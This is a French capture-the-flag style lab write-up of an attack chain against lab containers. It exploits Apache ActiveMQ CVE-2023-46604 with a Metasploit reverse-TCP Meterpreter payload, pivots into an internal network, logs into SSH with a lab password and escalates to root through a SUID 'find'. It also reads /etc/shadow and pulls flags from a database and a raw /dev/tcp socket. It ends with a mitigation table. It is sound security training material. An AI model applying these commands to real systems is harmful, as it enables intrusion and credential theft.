# TP6 · Exploitation, post-exploitation : entrer, pivoter, monter root

**Flags obtenus :**
- `FLAG{deep_dive_db_access}` — base de données interne
- `FLAG{lateral_movement_success}` — service de flag interne

---

## Mission 0 · Service exposé et sa version

- Scan ciblé `nmap -sV -p 61616 172.23.0.10` → **Apache ActiveMQ 5.17.3** (OpenWire).
- Confirmation de la version via la console web (`localhost:28161`, `admin`/`admin` → *Manage ActiveMQ broker*).
- Recherche de la CVE : **CVE-2023-46604**, listée au catalogue **KEV** de la CISA comme activement exploitée par des ransomwares (HelloKitty, TellYouThePass), score **CVSS 9.8–10.0 (Critique)** sur la fiche NVD.

<img width="1100" height="1190" alt="mission0-1-version-activemq" src="https://github.com/user-attachments/assets/d1d44f34-c248-45ec-9a53-e5e2fe3fc841" />


<img width="1100" height="447" alt="mission0-2-kev-ransomware" src="https://github.com/user-attachments/assets/32c17501-eaa6-4aad-92cf-396bbadc5532" />


<img width="1100" height="619" alt="mission0-3-cvss-nvd" src="https://github.com/user-attachments/assets/e830e75c-b5c3-424c-a5b7-a0911b7f2b67" />


**Résultat :** service + version + CVE + statut KEV identifiés avec certitude.

---

## Mission 1 · Obtenir une session sur le service exposé

- `search 2023-46604` → module `exploit/multi/misc/apache_activemq_rce_cve_2023_46604`.
- Configuration : `RHOSTS 172.23.0.10`, cible `Linux`, payload `cmd/linux/http/x64/meterpreter/reverse_tcp` avec `FETCH_SRVHOST`/`FETCH_SRVPORT` réglés sur l'adresse du conteneur d'attaque (`172.23.0.2`).
- Un premier essai a échoué (conflit de port 8080 entre `SRVPORT` et `FETCH_SRVPORT`), corrigé en changeant `SRVPORT` à 8888.
- `run` → session Meterpreter ouverte.


<img width="1100" height="1022" alt="mission1-1-recherche-module" src="https://github.com/user-attachments/assets/ef8cc75c-0e08-4d6d-938b-510c92366435" />


<img width="1100" height="963" alt="mission1-2-session-root" src="https://github.com/user-attachments/assets/edd26aa7-faca-4acd-bc32-a627337a967a" />


**Résultat :** session Meterpreter ouverte sur `172.23.0.10`, `getuid` → `root`. ActiveMQ désérialise un objet fourni par le client, et une classe Spring permet de charger un fichier XML distant — c'est cette désérialisation non contrôlée (OpenWire) qui exécute le code de l'attaquant.

---

## Mission 2 · Router vers le réseau interne et le scanner

- `ping -c 2 172.24.0.5` depuis le conteneur → 100 % de perte (réseau interne injoignable en direct).
- `route add 172.24.0.0/24 1` dans Metasploit (la session 1 sert de passerelle).
- Scan via `auxiliary/scanner/portscan/tcp` sur `172.24.0.4-172.24.0.6`, ports `22,80,3306,8080` → **80 ouvert sur .4** (portail), **3306 ouvert sur .5** (base de données), **8080 ouvert sur .6** (service de flag).


<img width="1100" height="1020" alt="mission2-1-pivot-scan" src="https://github.com/user-attachments/assets/9dade5b7-0e12-422c-96d7-35ea19da77a7" />


**Résultat :** le pivot fonctionne — Metasploit voit ces 3 services via la session, alors que le conteneur d'attaque ne les joint toujours pas directement. La machine ActiveMQ, compromise, sert de tremplin car elle a une patte dans les deux réseaux (dual-homed), sans filtrage entre eux.

---

## Mission 3 · Entrer sur le serveur interne et énumérer les droits

- `auxiliary/scanner/ssh/ssh_login` avec `RHOSTS 172.24.0.3`, `jump`/`jump3r!` → session SSH ouverte.
- `id` → `uid=1000(jump)`, utilisateur simple, pas root.
- `find / -perm -4000 2>/dev/null` → liste des binaires SUID. Parmi eux, **`/usr/bin/find`** est l'anomalie : ce n'est jamais un SUID root par défaut sur un système sain.


<img width="1100" height="759" alt="mission3-1-ssh-suid" src="https://github.com/user-attachments/assets/330cee12-5024-49ca-ad1b-fe601da281c1" />


**Résultat :** shell obtenu en tant que `jump`, binaire SUID anormal identifié (`find`).

---

## Mission 4 · Devenir root avec le SUID, puis lire la base de données

- `find . -exec /bin/bash -p \; -quit` (technique GTFOBins : `find` tourne avec l'euid de son propriétaire, root, et le transmet au shell lancé via `-exec`, à condition d'utiliser `-p` pour ne pas abandonner les privilèges).
- `id` → `euid=0(root)` confirmé.
- `head -1 /etc/shadow` → ligne lue avec succès, preuve de l'accès root.
- `background` puis module `auxiliary/admin/mysql/mysql_sql` sur `172.24.0.5` (`root`/`int3rnal`), requête `select * from corpdb.secrets`.


<img width="1100" height="428" alt="mission4-1-privesc-shadow" src="https://github.com/user-attachments/assets/2e2d9f59-2c0c-44f8-939c-e5695307ce28" />



<img width="1100" height="501" alt="mission4-2-flag-db" src="https://github.com/user-attachments/assets/3f1ce008-44c4-47b0-9b6b-f76d69407c7f" />


**Résultat :** `euid=0(root)` confirmé + `FLAG{deep_dive_db_access}` obtenu.

---

## Mission 5 · Prendre le flag du service de flag depuis le serveur interne

- `exec 3<>/dev/tcp/172.24.0.6/8080` → ouverture d'un socket TCP brut directement avec bash.
- `cat <&3` → lecture de la réponse.


<img width="1100" height="148" alt="mission5-1-flag-lateral" src="https://github.com/user-attachments/assets/016ab52a-61b7-460f-a31f-ae0dc9740d38" />


**Résultat :** `FLAG{lateral_movement_success}` obtenu.

---

## Mission 6 · Défense de chaque étape

| Attaque | Ce qui l'a permise | Parade | Risque résiduel |
|---|---|---|---|
| **RCE ActiveMQ** | Broker 5.17.3 exposé, désérialisation OpenWire non contrôlée | Patch management, ne pas exposer le port 61616 directement sur Internet, WAF en amont | Une future CVE non encore connue (0-day) reste possible sur un service exposé, même patché |
| **Pivot vers l'interne** | Machine compromise avec une patte dans les deux réseaux, aucun filtrage entre eux | Segmentation réseau, deny par défaut entre zones, bastion dédié pour les flux inter-zones | Un service qui doit légitimement communiquer entre les deux zones reste un point de passage possible s'il est compromis |
| **SSH sur le serveur interne** | Mot de passe faible, pas de MFA | Mots de passe forts, MFA, restriction par IP, fail2ban | Le facteur humain reste exploitable (phishing, réutilisation de mots de passe, vol de session) |
| **Escalade root (SUID find)** | Bit SUID actif sur un binaire qui n'en a pas besoin | Principe du moindre privilège, audit régulier des SUID, `no_new_privs` quand c'est possible | Un audit n'est jamais parfait : une mise à jour ou une mauvaise installation peut réintroduire la faille |

**Conclusion :** un seul service mal sécurisé en façade (RCE ActiveMQ), combiné à une absence de segmentation réseau, a suffi pour atteindre tout le réseau interne. C'est l'absence de segmentation (étape 2) qui a transformé une faille isolée en compromission totale.